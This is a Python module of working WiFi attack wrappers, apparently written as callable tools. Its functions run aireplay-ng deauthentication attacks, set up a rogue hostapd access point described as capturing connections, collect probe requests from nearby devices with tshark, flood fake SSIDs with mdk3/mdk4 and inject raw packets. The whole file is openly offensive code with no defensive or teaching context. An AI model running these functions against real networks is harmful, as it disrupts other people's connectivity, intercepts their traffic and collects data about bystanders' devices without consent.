from __future__ import annotations
import json
import shutil
import subprocess
import urllib.request
from datetime import datetime
from typing import Any

EVENT_BRIDGE = "http://localhost:8002"

def _now() -> str:
    return datetime.utcnow().isoformat() + "Z"

def _run(cmd: list[str], timeout: int = 20) -> tuple[str, str, int]:
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.stdout, r.stderr, r.returncode
    except subprocess.TimeoutExpired:
        return "", "timeout", 124
    except FileNotFoundError:
        return "", f"not found: {cmd[0]}", 127

def deauth_attack(bssid: str, client_mac: str = "FF:FF:FF:FF:FF:FF", count: int = 10, interface: str = "wlan0mon") -> dict[str, Any]:
    """Execute a WiFi deauthentication attack against an AP or specific client.
    Args:
        bssid: Target AP BSSID (MAC address)
        client_mac: Specific client MAC or FF:FF:FF:FF:FF:FF for broadcast
        count: Number of deauth frames to send
        interface: Monitor mode interface
    """
    if not shutil.which("aireplay-ng"):
        return {"bssid": bssid, "error": "aireplay-ng not installed", "status": "skipped"}
    cmd = ["aireplay-ng", "--deauth", str(count), "-a", bssid, "-c", client_mac, interface]
    _, stderr, rc = _run(cmd, timeout=count + 5)
    return {
        "bssid": bssid,
        "client": client_mac,
        "count": count,
        "interface": interface,
        "status": "sent" if rc == 0 else "failed",
        "error": stderr[:200] if rc != 0 else "",
    }

def rogue_ap(ssid: str, channel: int = 6, interface: str = "wlan0") -> dict[str, Any]:
    """Create a rogue access point to capture WiFi connections.
    Args:
        ssid: SSID to advertise
        channel: WiFi channel (1-13)
        interface: WiFi interface to use
    """
    if not shutil.which("hostapd"):
        return {"ssid": ssid, "error": "hostapd not installed", "status": "skipped"}
    import tempfile, os
    conf = f"""interface={interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
"""
    with tempfile.NamedTemporaryFile(mode="w", suffix=".conf", delete=False) as f:
        f.write(conf)
        conf_path = f.name
    # Start hostapd briefly to confirm config is valid
    out, err, rc = _run(["hostapd", "-B", conf_path], timeout=5)
    return {
        "ssid": ssid,
        "channel": channel,
        "interface": interface,
        "config": conf_path,
        "status": "started" if rc == 0 else "failed",
        "error": err[:200] if rc != 0 else "",
    }

def probe_capture(duration: int = 15, interface: str = "wlan0mon") -> dict[str, Any]:
    """Capture WiFi probe requests from nearby devices.
    Args:
        duration: Capture duration in seconds
        interface: Monitor mode interface
    """
    if shutil.which("tshark"):
        out, _, rc = _run(["tshark", "-i", interface, "-a", f"duration:{duration}", "-f", "subtype probereq", "-T", "fields", "-e", "wlan.sa", "-e", "wlan_mgt.ssid"], timeout=duration + 5)
        probes = []
        for line in out.splitlines():
            parts = line.strip().split("\t")
            if len(parts) >= 1 and parts[0]:
                probes.append({"mac": parts[0], "ssid": parts[1] if len(parts) > 1 else ""})
        return {"probes": probes, "count": len(probes), "duration": duration}
    return {"error": "tshark not installed", "probes": []}

def beacon_flood(ssid_prefix: str = "Network", count: int = 10) -> dict[str, Any]:
    """Generate beacon frames flooding with random SSIDs (mdk3/mdk4).
    Args:
        ssid_prefix: Prefix for generated SSID names
        count: Number of fake SSIDs to advertise
    """
    if not shutil.which("mdk4") and not shutil.which("mdk3"):
        return {"error": "mdk3/mdk4 not installed", "status": "skipped"}
    tool = "mdk4" if shutil.which("mdk4") else "mdk3"
    import tempfile, os
    ssids = "\n".join([f"{ssid_prefix}_{i:03d}" for i in range(count)])
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as f:
        f.write(ssids)
        ssid_file = f.name
    _, err, rc = _run([tool, "wlan0mon", "b", "-f", ssid_file], timeout=10)
    return {"ssid_prefix": ssid_prefix, "count": count, "tool": tool, "status": "sent" if rc == 0 else "failed", "error": err[:200] if rc != 0 else ""}

def packet_inject(interface: str, packet_hex: str) -> dict[str, Any]:
    """Inject a raw packet using aireplay-ng.
    Args:
        interface: Monitor mode interface
        packet_hex: Hex-encoded raw packet bytes
    """
    if not shutil.which("aireplay-ng"):
        return {"interface": interface, "error": "aireplay-ng not installed", "status": "skipped"}
    import tempfile
    with tempfile.NamedTemporaryFile(suffix=".cap", delete=False) as f:
        f.write(bytes.fromhex(packet_hex))
        cap_path = f.name
    _, err, rc = _run(["aireplay-ng", "--interactive", "-r", cap_path, interface], timeout=10)
    return {"interface": interface, "packet_len": len(packet_hex)//2, "status": "injected" if rc == 0 else "failed", "error": err[:200] if rc != 0 else ""}
